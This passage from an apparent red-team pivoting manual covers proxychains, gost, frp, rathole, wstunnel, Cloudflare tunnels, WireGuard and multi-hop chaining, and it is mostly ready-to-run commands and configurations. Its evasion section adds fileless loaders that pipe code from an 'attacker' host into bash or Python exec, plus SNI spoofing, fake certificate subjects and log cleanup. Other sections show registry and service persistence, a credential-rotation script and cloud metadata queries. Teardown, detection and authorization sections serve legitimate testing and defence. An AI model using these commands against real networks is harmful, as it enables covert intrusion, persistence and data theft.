localnet 127.0.0.0/255.0.0.0    # bypass the proxy for these ranges (IPv6 supported since 4.16)
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
# socks5://user:pass@127.0.0.1:1080        # alternative syntax (4.14+)
# socks5 unix:/home/user/.ssh/sock/socks.sock   # first hop over a Unix socket (4.18+)
```

### 12.2 Chain Configuration Types

| Mode | Behaviour |
|------|-----------|
| `strict_chain` | Every proxy in order; any dead proxy fails the connection |
| `dynamic_chain` | Skips dead proxies, keeps order |
| `round_robin_chain` | Rotates across proxies, skipping dead ones |
| `random_chain` | Random order; the number of hops is fixed by `chain_len` — useful for testing detection |

### 12.3 Application Integration

```bash
# Explicit config file and quiet mode
proxychains4 -f /tmp/pivot.conf -q curl http://10.10.10.5/
PROXYCHAINS_CONF_FILE=/tmp/pivot.conf proxychains4 firefox

# TCP connect scan only — SYN, UDP, and ICMP cannot traverse SOCKS
proxychains4 nmap -n -sT -Pn -sV -p 22,80,443,445 10.10.10.0/24

# Web application testing, SSH, and file transfer
proxychains4 sqlmap -u "http://10.10.10.5/page.php?id=1"
proxychains4 ssh user@internal_host
proxychains4 scp file.txt user@internal_host:/tmp/

# Standalone DNS lookup through the chain: the legacy proxyresolv script from the source tree
# (not installed by make install; needs dig or drill; defaults to 8.8.8.8, so point it at internal DNS)
DNS_SERVER=10.10.10.53 ./src/proxyresolv internal_host.corp.local
```

## 13. Modern Single-Binary Tunnels and Reverse Proxies

:::note
Go and Rust tunnels dominate recent engagements because they ship as static binaries for every platform, tolerate CDN and proxy traversal, and need no runtime on the pivot. All commands below were checked against the versions in the 1.4 matrix.
:::

### 13.1 gost (3.3.3)

gost ("GO Simple Tunnel") is a protocol multiplexer: SOCKS5, HTTP, Shadowsocks, relay, TLS, WebSocket, QUIC, KCP, SSH, ICMP, and TUN can be stacked into forwarding chains on one command line.

```bash
# SOCKS5 proxy with optional UDP-over-TCP
gost -L socks5://user:pass@:1080
gost -L socks5://:1080?udp=true

# Local TCP / UDP port forwarding
gost -L tcp://:8080/192.168.1.1:80
gost -L udp://:10053/192.168.1.1:53
gost -L "tcp://:8000-8003/192.168.1.1:8000"          # port range, many-to-one

# Forward through a chain (SOCKS5 or a standard sshd)
gost -L tcp://:8080/192.168.1.1:80 -F socks5://192.168.1.2:1080
gost -L tcp://:8080/192.168.1.1:80 -F sshd://user:pass@192.168.1.2:22

# Server-side forwarding: the target is chosen on the server, the client just attaches
gost -L tls://:8443/192.168.1.1:80                    # server
gost -L tcp://:8080 -F forward+tls://server:8443      # client

# Reverse forwarding through a relay that supports BIND
gost -L "relay+tls://:8421?bind=true"                  # relay; BIND is off by default (or socks5://:1080?bind=true)
gost -L rtcp://:2222/127.0.0.1:22 -F relay+tls://relay:8421   # pivot exposes its sshd on relay:2222

# Tunnel protocol for reverse proxies over WebSocket: server, pivot, and visitor share one tunnel ID (UUID)
gost -L "tunnel+wss://:443?tunnel.direct=true"                                            # server (VPS)
gost -L rtcp://:0/192.168.1.1:80 -F "tunnel+wss://vps.example.com:443?tunnel.id=<uuid>"    # pivot
gost -L tcp://:8000 -F "tunnel+wss://vps.example.com:443?tunnel.id=<uuid>"                # visitor: :8000 reaches 192.168.1.1:80

# Layer-3 TUN between two gost peers (wireguard-go based). The server side (pivot, reachable on UDP 8421)
# also needs IP forwarding and NAT as in 13.7; the client routes the internal subnet through it
gost -L "tun://:8421?net=192.168.123.1/24"                                                       # server (pivot)
gost -L "tun://:0/PIVOT_IP:8421?net=192.168.123.2/24&route=10.10.10.0/24&gw=192.168.123.1"        # client (attacker)

# YAML configuration file (services, chains, auth, bypass rules)
gost -C gost.yml
```

### 13.2 frp (0.72.0)

frp is a reverse proxy that exposes services behind NAT to a VPS running `frps`. Configuration is TOML (INI is deprecated); since 0.50 TLS is on by default. Note that some AV products flag `frpc` as malware.

```toml
# frps.toml — attacker VPS
bindPort = 7000
auth.method = "token"
auth.token = "change-me"
allowPorts = [
  { start = 6000, end = 6100 },
  { single = 1080 },
  { single = 6339 }
]
```

```toml
# frpc.toml — pivot
serverAddr = "vps.example.com"
serverPort = 7000
auth.method = "token"
auth.token = "change-me"
transport.tls.enable = true
# transport.protocol = "kcp"      # or "quic", "wss" — alternate control-channel transports
# transport.proxyURL = "http://user:pwd@192.168.1.128:8080"   # reach frps through a proxy (tcp only)

# SOCKS5 exiting at the pivot
[[proxies]]
name = "socks"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"
# username = "u"
# password = "p"

# Direct TCP and UDP mappings
[[proxies]]
name = "rdp-dc01"
type = "tcp"
localIP = "10.10.10.5"
localPort = 3389
remotePort = 6339

[[proxies]]
name = "dns"
type = "udp"
localIP = "10.10.10.53"
localPort = 53
remotePort = 6000

# STCP: nothing exposed publicly; only another frpc "visitor" with the secretKey can reach it
[[proxies]]
name = "secret-socks"
type = "stcp"
secretKey = "another-secret"
[proxies.plugin]
type = "socks5"
```

```toml
# visitor config on the attacker workstation (for the STCP service above)
serverAddr = "vps.example.com"
serverPort = 7000
auth.method = "token"
auth.token = "change-me"                # frps checks the token on every login, visitors included

[[visitors]]
name = "secret-socks-visitor"
type = "stcp"
serverName = "secret-socks"
secretKey = "another-secret"
bindAddr = "127.0.0.1"
bindPort = 1080
```

```bash
./frps -c frps.toml
./frpc -c frpc.toml
./frpc verify -c frpc.toml     # validate config
./frpc reload -c frpc.toml     # hot-reload proxies (requires webServer in frpc.toml)
./frpc status -c frpc.toml
```

:::tip No client needed
`frps` can expose an SSH gateway (`sshTunnelGateway.bindPort = 2200`) so a pivot with nothing but an `ssh` client can register a reverse proxy:
`ssh -R :80:127.0.0.1:8080 v0@vps.example.com -p 2200 tcp --proxy_name "test-tcp" --remote_port 9090`
:::

### 13.3 rathole

rathole is a lighter frp alternative with mandatory per-service tokens and built-in Noise encryption (a key pair from `rathole --genkey`, no certificates to mint). It has no SOCKS plugin — run microsocks locally and forward its port.

```toml
# server.toml — VPS
[server]
bind_addr = "0.0.0.0:2333"
default_token = "use_a_secret_that_only_you_know"

[server.transport]
type = "noise"                   # or "tcp", "tls", "websocket" (+ tls = true)

[server.transport.noise]         # Noise_NK: the server holds the private key
local_private_key = "<private key from rathole --genkey>"

[server.services.socks]
type = "tcp"
bind_addr = "0.0.0.0:1080"

[server.services.rdp]
type = "tcp"
bind_addr = "0.0.0.0:6339"
```

```toml
# client.toml — pivot
[client]
remote_addr = "vps.example.com:2333"
default_token = "use_a_secret_that_only_you_know"

[client.transport]
type = "noise"

[client.transport.noise]         # the client pins the server's public key
remote_public_key = "<public key from rathole --genkey>"

[client.services.socks]
type = "tcp"
local_addr = "127.0.0.1:1080"   # microsocks or any other local SOCKS5 server

[client.services.rdp]
type = "tcp"
local_addr = "10.10.10.5:3389"  # services may also be type = "udp"
```

```bash
rathole --server server.toml      # mode is auto-detected when only one block is present
rathole --client client.toml
```

### 13.4 wstunnel (11.1.0)

wstunnel carries TCP, UDP, Unix sockets, stdio, SOCKS5, HTTP, and transparent proxies over WebSocket, HTTP/2, or WebTransport (HTTP/3 over QUIC). It was rewritten in Rust at 7.0 and the CLI changed completely; ignore pre-7.0 examples.

```bash
# Server (VPS). Embedded self-signed cert by default; bring your own for stealth
wstunnel server wss://0.0.0.0:443
wstunnel server wss://0.0.0.0:443 --tls-certificate fullchain.pem --tls-private-key privkey.pem \
    --restrict-http-upgrade-path-prefix h3GywpDrP6gJEdZ6xbJbZZVFmvFZDCa4KcRd
wstunnel server --enable-webtransport wss://0.0.0.0:443     # also serve QUIC on the same port (wts://)

# Reverse SOCKS: the VPS listens on 1212; traffic exits at the pivot
wstunnel client -R 'socks5://[::]:1212?login=admin&password=admin' \
    -P h3GywpDrP6gJEdZ6xbJbZZVFmvFZDCa4KcRd wss://vps.example.com:443

# Reverse TCP / UDP forwards
wstunnel client -R 'tcp://[::]:8000:localhost:8000' -R 'udp://1212:10.10.10.53:53' wss://vps.example.com:443

# Attacker-side client behind a corporate proxy
wstunnel client -L 'tcp://9999:127.0.0.1:22' -p http://mycorporateproxy:8080 wss://vps.example.com:443

# Local SOCKS with a connection pool, SNI camouflage, and a custom path prefix
wstunnel client -L socks5://127.0.0.1:8888 -c 5 --tls-sni-override=www.microsoft.com -P <secret> wss://vps.example.com:443

# Alternate transports: HTTP/2 and WebTransport
wstunnel client -L socks5://127.0.0.1:8888 https://vps.example.com:443
wstunnel client -L socks5://127.0.0.1:8888 wts://vps.example.com:443

# Transparent proxy (Linux, needs CAP_NET_ADMIN) for non-proxy-aware tools
sudo wstunnel client -L 'tproxy+tcp://1080' -L 'tproxy+udp://1080' wss://vps.example.com:443

# stdio mode for ProxyCommand
ssh -o ProxyCommand="wstunnel client --log-lvl=off -L stdio://%h:%p wss://vps.example.com:443" user@internal-host
```

WireGuard over wstunnel yields a full layer-3 VPN over WebSocket/TLS:

```bash
wstunnel server --restrict-to localhost:51820 wss://[::]:443
wstunnel client -L 'udp://51820:localhost:51820?timeout_sec=0' wss://vps.example.com:443
# WireGuard peer: Endpoint = localhost:51820, MTU ~1400, PersistentKeepalive = 20
sudo wg-quick up wg0
```

### 13.5 Cloudflare Tunnel (cloudflared 2026.11.2)

`cloudflared` makes outbound-only HTTP/2 or QUIC connections to Cloudflare's edge, which is rarely blocked and blends with legitimate SaaS traffic. Quick Tunnels need no account and return a random `trycloudflare.com` hostname; use named tunnels for stable hostnames and TCP services.

```bash
# Expose a service reachable from the pivot (no account needed)
cloudflared tunnel --url http://127.0.0.1:8080
cloudflared tunnel --hello-world                       # connectivity test

# Named tunnel: authenticate, create, route DNS, then run
cloudflared tunnel login
cloudflared tunnel create corp-pivot
cloudflared tunnel route dns corp-pivot pivot.example.com
cloudflared tunnel run corp-pivot

# Access a TCP service published through a tunnel (SSH, RDP)
cloudflared access tcp --hostname rdp.example.com --url 127.0.0.1:13389
```

:::warning Third-party dependency
Cloudflare terminates TLS on both legs. Treat it as a trusted third party for engagement data and check the ROE before routing client traffic through a SaaS CDN.
:::

### 13.6 bore (0.6.0) and Public Relays

bore exposes a local TCP port on a remote server in ~400 lines of Rust; `bore.pub` is a public, unauthenticated, unencrypted relay — self-host for anything sensitive.

```bash
bore local 8000 --to bore.pub                        # remote port assigned randomly
bore local 3389 --to relay.example.com --port 2389 --secret my_secret_string   # must fall inside the server's range
bore server --secret my_secret_string --min-port 2000 --max-port 3000
```

### 13.7 WireGuard as a Generic Layer-3 Pivot

When the pivot can run a kernel or userspace WireGuard peer, every tool on the attacker side works natively. gost's `tun://` and wstunnel's UDP relay wrap the same primitive; Sliver's `wg` listener (8.5) also speaks WireGuard but only reaches targets through its port-forward and SOCKS helpers.

```bash
# Key pair
wg genkey | tee privatekey | wg pubkey > publickey
```

```ini
# VPS /etc/wireguard/wg0.conf  (server role)
[Interface]
Address = 10.200.0.1/24
ListenPort = 51820
PrivateKey = <vps-private-key>
PostUp = iptables -t nat -A POSTROUTING -s 10.200.0.0/24 -o eth0 -j MASQUERADE
PostDown = iptables -t nat -D POSTROUTING -s 10.200.0.0/24 -o eth0 -j MASQUERADE

[Peer]
PublicKey = <pivot-public-key>
AllowedIPs = 10.200.0.2/32, 10.10.10.0/24     # the pivot's address plus the subnets it can reach
```

```ini
# Pivot /etc/wireguard/wg0.conf
[Interface]
Address = 10.200.0.2/24
PrivateKey = <pivot-private-key>
MTU = 1420

[Peer]
PublicKey = <vps-public-key>
Endpoint = vps.example.com:51820
AllowedIPs = 10.200.0.0/24
PersistentKeepalive = 25
```

```bash
sudo wg-quick up wg0                                  # on both ends; wg-quick routes every AllowedIPs entry,
                                                      # so the VPS needs no manual route for 10.10.10.0/24
# On the pivot, enable forwarding so 10.200.0.1 can reach 10.10.10.0/24
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -s 10.200.0.0/24 -o eth1 -j MASQUERADE
```

## 14. Advanced Pivot Chaining Methodologies

:::note
The following examples combine multiple pivoting techniques and assume prior establishment of each tunnel or session as described in the previous sections. Adjust hostnames, IPs, ports, and tool invocations for your topology.
:::

### 14.1 Multi-Hop Architecture Design

Effective pivot chaining requires systematic network mapping and route optimization across multiple security boundaries:

```text
Internet → DMZ Host → Internal Network → Workstation → Restricted Network → Critical Server
```

The following sequence diagram illustrates the establishment of a complete multi-hop pivot chain:

```mermaid
sequenceDiagram
    participant A as Attacker
    participant D as DMZ Host
    participant I as Internal Host
    participant W as Workstation
    participant C as Critical Server

    Note over A,C: Phase 1: Initial Compromise
    A->>D: Exploit web application
    D-->>A: Reverse shell established

    Note over A,C: Phase 2: First Pivot Setup
    A->>D: Deploy Chisel client (R:socks)
    D->>A: Chisel tunnel: DMZ→Attacker
    A->>A: SOCKS on 127.0.0.1:1080

    Note over A,C: Phase 3: Internal Network Access
    A->>I: Scan internal network (via SOCKS)
    A->>I: Exploit internal service
    I-->>A: Meterpreter session (via tunnel)

    Note over A,C: Phase 4: Second Pivot Setup
    A->>I: Deploy Ligolo-ng agent
    I->>A: Ligolo tunnel: Internal→Attacker
    A->>A: autoroute (interface, routes, tunnel)

    Note over A,C: Phase 5: Workstation Compromise
    A->>W: Lateral movement (direct via TUN)
    W-->>A: Sliver session established

    Note over A,C: Phase 6: Final Pivot
    A->>W: pivots tcp + generate --tcp-pivot
    W->>A: Nested pivot chain through the workstation
    A->>C: Access critical systems (via pivot chain)

    Note over A,C: Result: Full Network Compromise
```

#### Implementation Strategy:

1. **Initial Foothold**: Compromise externally accessible system
2. **Network Reconnaissance**: Enumerate internal network topology
3. **Lateral Movement**: Establish additional compromised hosts — credential theft often precedes this step (see [Brute Force & Credential Attacks](../cyber/bruteforce_guide.md))
4. **Route Optimization**: Configure efficient traffic routing
5. **Persistence**: Maintain reliable communication channels
6. **Teardown**: Follow the checklist in section 17

### 14.2 Hierarchical Routing Implementation

```bash
# Primary route through most stable pivot
ip route add 10.10.0.0/16 via 192.168.1.100 dev eth0 metric 1

# Secondary route for redundancy
ip route add 10.10.0.0/16 via 192.168.1.101 dev eth0 metric 10

# Load balancing across multiple paths
ip route add 10.10.0.0/16 nexthop via 192.168.1.100 weight 1 nexthop via 192.168.1.101 weight 1

# Multiple Ligolo-ng tunnels to the same network: prefer the first interface
sudo ip route add 10.10.0.0/16 dev evil-cha metric 5
sudo ip route add 10.10.0.0/16 dev evil-cha-2 metric 10
```

### 14.3 Cascade Tunneling Example

Each hop reuses the previous tunnel as its transport. This example carries Ligolo-ng agent traffic from an internal host with no egress over a Chisel tunnel from the DMZ host, then adds a second Ligolo-ng hop through a listener on that agent:

```bash
# Attacker: Chisel server (reverse remotes allowed) and the Ligolo-ng proxy on its default :11601
chisel server --port 443 --tls-domain chisel.example.com --auth user:pass --reverse
./proxy -selfcert

# Hop 1 (DMZ host): R:socks gives attacker tools a SOCKS5 proxy on 127.0.0.1:1080 that exits at the DMZ;
# 0.0.0.0:11601:127.0.0.1:11601 listens on the DMZ host and relays to the Ligolo-ng proxy on the attacker
chisel client --auth user:pass https://chisel.example.com R:socks 0.0.0.0:11601:127.0.0.1:11601

# Hop 2 (internal host): the agent calls back through the DMZ relay instead of the internet
./agent -connect dmz_ip:11601 -accept-fingerprint <fp>

# Hop 3 (deeper segment): connect through a listener on the hop 2 agent
# [Agent : user@internal] » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:11601 --tcp
./agent -connect internal_ip:4444 -accept-fingerprint <fp>

# Tools then run directly against the deepest subnet through the Ligolo-ng TUN
nmap -n -sV -PE --unprivileged 172.16.0.0/16
```

### 14.4 Mixing Stacks

| Need | Combination |
|------|-------------|
| Metasploit modules through a Sliver session | `socks5 start` in Sliver, then `setg Proxies socks5h://127.0.0.1:1081` in msfconsole; use bind payloads, since reverse callbacks (even with `ReverseAllowProxy`) go straight to LHOST |
| Sliver implant through a Ligolo-ng tunnel | `generate --mtls <c2>` with the server reachable through `autoroute`, or `--tcp-pivot` listener on an existing session |
| Browser access to an internal web app | Ligolo-ng `autoroute` (no proxy settings) or Chisel `R:socks` with the browser's SOCKS5 setting |
| UDP scans of an internal segment | Ligolo-ng (UDP relayed) or WireGuard; proxychains and SOCKS5-TCP tools cannot |
| Egress through a CDN-only network | Chisel over Cloudflare WebSockets or wstunnel `wss://` with `--tls-sni-override` |

## 15. Detection Evasion and Operational Security

:::note
Evasion strategies assume prior knowledge of defensive monitoring systems and network policies in your environment. Adapt timing, protocol, and behavioral parameters to maximize stealth in your particular context.
:::

### 15.1 Operational Timeline and Evasion Strategy

The following timeline illustrates optimal timing and sequencing of evasion techniques throughout an operation:

```mermaid
gantt
    title Detection Evasion Timeline
    dateFormat  HH:mm
    axisFormat %H:%M

    section Phase 1: Reconnaissance
    Network Discovery     :recon1, 09:00, 10:00
    Service Enumeration   :recon2, after recon1, 11:00
    Vulnerability Assessment :recon3, after recon2, 12:00

    section Phase 2: Initial Access
    Business Hours Check  :access1, 13:00, 13:15
    Exploit Deployment    :access2, after access1, 13:45
    Persistence Setup     :access3, after access2, 14:15

    section Phase 3: Pivot Establishment
    Traffic Analysis      :pivot1, 14:30, 14:45
    Tunnel Setup (HTTPS)  :pivot2, after pivot1, 15:15
    Connection Testing    :pivot3, after pivot2, 15:30

    section Phase 4: Lateral Movement
    Credential Harvesting :lateral1, 15:45, 16:00
    Internal Reconnaissance :lateral2, after lateral1, 16:30
    Secondary Compromise  :lateral3, after lateral2, 17:00

    section Phase 5: Stealth Maintenance
    Log Cleanup          :stealth1, 17:15, 17:30
    Traffic Normalization :stealth2, 17:30, 18:00
    Persistence Validation :stealth3, after stealth2, 18:15

    section Phase 6: Data Exfiltration
    Target Identification :exfil1, 08:00, 08:30
    Staged Collection    :exfil2, after exfil1, 09:00
    Covert Transfer      :exfil3, after exfil2, 10:00
```

### 15.2 Traffic Analysis Evasion

#### Protocol Mimicry Techniques:

```bash
# Chisel: valid certificate, custom Host header, SNI matching an allowed domain
chisel server --port 443 --tls-domain cdn.example.com --auth user:pass --reverse --backend http://127.0.0.1:8081
chisel client --auth user:pass --hostname cdn.example.com --sni cdn.example.com \
    --header "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)" https://cdn.example.com R:socks

# Ligolo-ng: avoid the default "ligolo" self-cert CN
./proxy -selfcert -selfcert-domain cdn.example.com

# wstunnel: path prefix acts as a shared secret; override SNI to a domain the proxy allows
wstunnel server --restrict-http-upgrade-path-prefix h3GywpDrP6gJEdZ6xbJbZZVFmvFZDCa4KcRd wss://[::]:443
wstunnel client -L socks5://127.0.0.1:8888 --tls-sni-override=www.google.com -P h3GywpDrP6gJEdZ6xbJbZZVFmvFZDCa4KcRd wss://vps.example.com:443

# Sliver: HTTP C2 profile modelled on the target's real web infrastructure
sliver > c2profiles generate --file urls.txt --name corp-iis --template default --import
sliver > generate --http https://c2.example.com --c2profile corp-iis --skip-symbols --os windows --format exe

# Self-signed certificate generation for stunnel / socat / Chisel TLS
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes \
    -subj "/C=US/ST=CA/L=San Francisco/O=Legitimate Corp/CN=*.legitimate.com"
```

#### Timing Randomization:

```python
import random
import time

def jittered_connection(min_delay=1, max_delay=30):
    delay = random.uniform(min_delay, max_delay)
    time.sleep(delay)
    # Establish connection
```

Sliver exposes jitter natively (`generate beacon --seconds --jitter`, `reconfig --beacon-interval --beacon-jitter`); Havoc's `sleep <delay> <jitter>` and `config workinghours` do the same.

#### Volume Control Implementation:

```bash
# Bandwidth limiting with tc (traffic control)
tc qdisc add dev eth0 root handle 1: htb default 12
tc class add dev eth0 parent 1: classid 1:1 htb rate 100mbit
tc class add dev eth0 parent 1: classid 1:12 htb rate 1mbit ceil 2mbit

# Application-level rate limiting
pv -L 1024 < largefile.dat | nc target_host 443

# frp per-proxy bandwidth limit
# transport.bandwidthLimit = "1MB"
```

### 15.3 Behavioral Analysis Evasion

#### Credential Management:

```bash
# Credential rotation script
#!/bin/bash
CREDS=("user1:pass1" "user2:pass2" "user3:pass3")
CURRENT_CRED=${CREDS[$RANDOM % ${#CREDS[@]}]}

# Use credential for connection
ssh -o PasswordAuthentication=yes ${CURRENT_CRED%:*}@target_host
```

#### Session Timing Patterns:

```python
import datetime
import time

def is_business_hours():
    now = datetime.datetime.now()
    return (now.weekday() < 5 and
            9 <= now.hour <= 17)

def wait_for_business_hours():
    while not is_business_hours():
        time.sleep(3600)  # Check every hour
```

#### Process Injection for Stealth:

```powershell
# PowerShell process injection (P/Invoke skeleton)
$code = @"
[DllImport("kernel32.dll")]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);
"@

Add-Type -MemberDefinition $code -Name Win32 -Namespace Win32Functions
```

### 15.4 Memory-Only Operations

#### Fileless Agent Deployment:

```bash
# Linux memory execution
curl -s http://attacker/agent | bash

# PowerShell reflective loading
$bytes = [System.Convert]::FromBase64String($agent_b64)
$assembly = [System.Reflection.Assembly]::Load($bytes)
$assembly.EntryPoint.Invoke($null, @(,$args))

# Python bytecode execution
exec(compile(requests.get('http://attacker/agent.py').text, '<string>', 'exec'))
```

#### In-Memory Tunneling:

```c
// C implementation for memory-resident tunneling
#include <windows.h>
#include <winsock2.h>

DWORD WINAPI TunnelThread(LPVOID lpParam) {
    // Socket creation and traffic relay in memory
    SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
    // Implementation details...
    return 0;
}

int main() {
    CreateThread(NULL, 0, TunnelThread, NULL, 0, NULL);
    return 0;
}
```

### 15.5 CDN and Fronting Techniques

Classic domain fronting — one host in TLS SNI, another in the HTTP `Host` header — is no longer viable on the major CDNs, which reject mismatches. The modern equivalents keep SNI and Host consistent and rely on the CDN as a legitimate reverse proxy (MITRE ATT&CK [T1090.004](https://attack.mitre.org/techniques/T1090/004/) — Proxy: External Proxy):

- **Chisel and wstunnel over Cloudflare WebSockets** (sections 3 and 13.4): the CDN terminates TLS, so use the inner SSH fingerprint or a wstunnel path prefix for end-to-end authentication.
- **cloudflared named tunnels** (13.5): outbound-only HTTP/2 or QUIC to the CDN edge.
- **DNS over HTTPS resolvers** for tools that need DNS but are forced through HTTPS proxies:

```bash
curl -H "Accept: application/dns-json" \
     "https://cloudflare-dns.com/dns-query?name=data.evil.com&type=TXT"
```

#### Steganographic Tunneling:

```python
# Hide data in HTTP headers
headers = {
    'User-Agent': 'Mozilla/5.0',
    'X-Forwarded-For': base64_encode(command),
    'Accept-Language': encrypt(data)
}
```

## 16. Platform-Specific Implementation Considerations

:::note
Adapt scripts, service definitions, and persistence mechanisms to your platform (Linux, Windows, container, or cloud). Substitute example IPs, file paths, and user names as required.
:::

### 16.1 Linux-Specific Techniques

Modern distributions route through nftables; `iptables` commands are translated by the `iptables-nft` compatibility layer and still work but the native syntax is shown alongside (MITRE ATT&CK T1090 — Proxy):

```bash
# iptables (compatibility layer) DNAT
iptables -t nat -A PREROUTING -p tcp --dport 8080 -j DNAT --to-destination 192.168.1.100:80
iptables -t nat -A POSTROUTING -j MASQUERADE

# nftables equivalent
nft add table ip nat
nft add chain ip nat prerouting '{ type nat hook prerouting priority -100 ; }'
nft add chain ip nat postrouting '{ type nat hook postrouting priority 100 ; }'
nft add rule ip nat prerouting tcp dport 8080 dnat to 192.168.1.100:80
nft add rule ip nat postrouting masquerade
```

:::warning Persistent State
These NAT rules are not saved by default on most distros but may persist if `iptables-save` / `netfilter-persistent` / `nft list ruleset` is in use. Flush NAT rules after your engagement:
```bash
iptables -t nat -F
nft delete table ip nat
```
:::

```bash
# systemd service for persistence (pair with a hardened unit; shown for teardown awareness)
cat > /etc/systemd/system/tunnel.service << EOF
[Unit]
Description=Network Tunnel Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/bin/chisel client --auth user:pass server:8080 R:socks
Restart=on-failure
DynamicUser=yes

[Install]
WantedBy=multi-user.target
EOF
```

### 16.2 Windows-Specific Implementations

```cmd
REM Registry-based persistence
reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v "Updater" /t REG_SZ /d "plink.exe -ssh -batch -D 9050 -N user@server"

REM Service creation for persistence
sc create TunnelService binPath= "C:\Windows\System32\plink.exe -ssh -batch -D 9050 -N user@server"
sc config TunnelService start= auto

REM Sliver service implants use whatever --service-name you set (psexec defaults to "Sliver")
sc query WindowsUpdate
```

### 16.3 Container and Cloud Environments

```bash
# Docker container pivoting (host networking to reach the container's neighbours)
docker run -d --network host -v /tmp:/tmp tunnel-image

# Kubernetes pod networking
kubectl port-forward pod/pivot-pod 8080:80
kubectl port-forward svc/internal-svc 13389:3389

# Kubernetes API server as a pivot: services/proxy subresource
kubectl get --raw "/api/v1/namespaces/default/services/internal-svc:80/proxy/"

# Cloud metadata services: GCP (Metadata-Flavor header), then AWS IMDSv2 (fetch a session token first)
curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 300")
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

## 17. Pivot Teardown Checklist

Every artifact below survives the tunnel process unless removed explicitly. Walk the list in engagement documentation and capture the output as evidence.

| Component | Teardown |
|-----------|----------|
| OpenSSH master/forwards | `ssh -S <socket> -O exit <host>`; remove `~/.ssh/sockets/*` |
| sshuttle | `kill <pid>`; confirm `nft list ruleset` / `iptables -t nat -S` show no sshuttle chains |
| Chisel | `kill <client/server pid>`; remove dropped binaries and `users.json`; delete `~/.cache/chisel` on the server |
| Ligolo-ng | `tunnel_stop`, `route_del`, `interface_delete`, `kill` the agent; `sudo ip tuntap del dev <name> mode tun`; remove `ligolo-selfcerts/`, `ligolo-ng.history`, `ligolo-ng.yaml` (keeps interfaces, routes, and web users), and `ui.log` if the Web UI ran |
| Metasploit | `route flush`, `portfwd flush`, `jobs -k <id>`, `pivot remove -i <id>` for named pipes, `unsetg Proxies ReverseAllowProxy` |
| Sliver | `socks5 stop`, `portfwd rm`, `rportfwd rm`, `wg-portfwd rm`, `wg-socks stop`, `pivots stop`; `beacons rm`/`kill` implants; `wg-quick down sliver-wg` |
| Havoc | `socks kill`, `rportfwd remove`, `pivot disconnect`, `exit process` on each Demon |
| Villain | `kill <id>` or `exit`; `purge` to drop implant metadata |
| Windows | `netsh interface portproxy reset`; `sc delete TunnelService`; remove Run keys, `plink.exe`, and `ssh.exe`-spawned processes |
| Linux | `iptables -t nat -F` / `nft delete table ip nat`; `systemctl disable --now tunnel.service` and delete the unit; `tc qdisc del dev eth0 root` |
| Proxychains-ng | restore `/etc/proxychains.conf`; unset `PROXYCHAINS_CONF_FILE` |
| Go/Rust tunnels | stop `gost`, `frpc`/`frps`, `rathole`, `wstunnel`, `cloudflared`, `bore`, `iodine`/`iodined`, `ptunnel-ng`, `microsocks`, `neoreg.py`; delete tunnels in the Cloudflare dashboard; remove the uploaded `tunnel.<ext>` from the web root and the local `neoreg_servers/` output |
| WireGuard | `wg-quick down wg0`; delete peer config from the VPS |

## 18. Monitoring and Defensive Considerations

:::note
Defensive strategies and detection patterns provided here are examples; always tune IDS/IPS and SIEM rules to your organizational network profile and risk posture.
:::

### 18.1 Detection Signatures

Network defenders should monitor for the following indicators:

#### Connection Pattern Analysis:
- Long-lived outbound connections on common ports (22, 80, 443) from servers that normally only serve inbound traffic
- Regular keepalive intervals (Chisel defaults to 25 s, wstunnel to 30 s, Ligolo-ng reconnects every 20 s) with fixed payload sizes
- Connections to newly registered domains, free CDN hostnames (`trycloudflare.com`, `bore.pub`, `wisper.gost.run`), or VPS providers from internal segments
- Beacon periodicity and jitter characteristic of Sliver, Havoc, or Villain callbacks

#### Protocol Analysis:
- TLS fingerprints (JA3/JA4) that do not match any managed browser or agent on the host — Go and Rust binaries carry distinctive ClientHellos
- HTTP/1.1 Upgrade requests to WebSocket endpoints that carry no legitimate application traffic, or HTTP/2 streams that stay open with no server push
- DNS queries with high-entropy labels, long TXT/NULL records, or a single subdomain receiving thousands of queries per hour (iodine, dnscat2, Sliver DNS)
- ICMP echo packets with identical payload sizes and regular timing, or echo replies without matching requests from the host (ptunnel-ng)
- Self-signed certificates with default tool CNs (Ligolo-ng's `ligolo`) or wstunnel's default certificate (generated at startup, subject `C=FR` only, no CN) offered on internal interfaces
- New listening sockets on workstations (`netstat`, `Get-NetTCPConnection`) and new TUN/Wintun adapters

For traffic capture and analysis during pivoting operations, see [PCAP Analysis Guide](../cyber/pcap_guide.md).

### 18.2 Defensive Countermeasures

```bash
# Network segmentation enforcement (nftables)
nft add rule inet filter forward ip saddr 192.168.100.0/24 ip daddr 192.168.200.0/24 drop

# Deep packet inspection
snort -c /etc/snort/snort.conf -i eth0

# Connection monitoring
netstat -antlp | grep ESTABLISHED | awk '{print $5}' | cut -d: -f1 | sort | uniq -c | sort -nr

# Server-side: disable SSH forwarding except where required
# sshd_config: AllowTcpForwarding no   (or PermitOpen / PermitListen allow-lists)
```

```powershell
# Windows: audit portproxy rules and IP Helper usage
Get-NetFirewallRule -DisplayGroup "IP Helper" | Format-Table DisplayName, Enabled
netsh interface portproxy show all
Get-NetAdapter | Where-Object { $_.InterfaceDescription -match "Wintun|TUN|TAP" }
```

## 19. Legal and Ethical Considerations

:::note
All activities must be performed with explicit written authorization. Always maintain thorough documentation and comply with all relevant legal and ethical standards for your jurisdiction and engagement.
:::

### 19.1 Authorization Requirements

All pivoting techniques described in this manual must only be employed within the scope of:
- Authorized penetration testing engagements
- Red team exercises with explicit approval
- Security research in controlled environments
- Defensive security training and education

### 19.2 Documentation Requirements

Comprehensive documentation must include:
- Scope of testing authorization
- Network segments accessed through pivoting
- Tools and techniques employed (including versions from the matrix in 1.4)
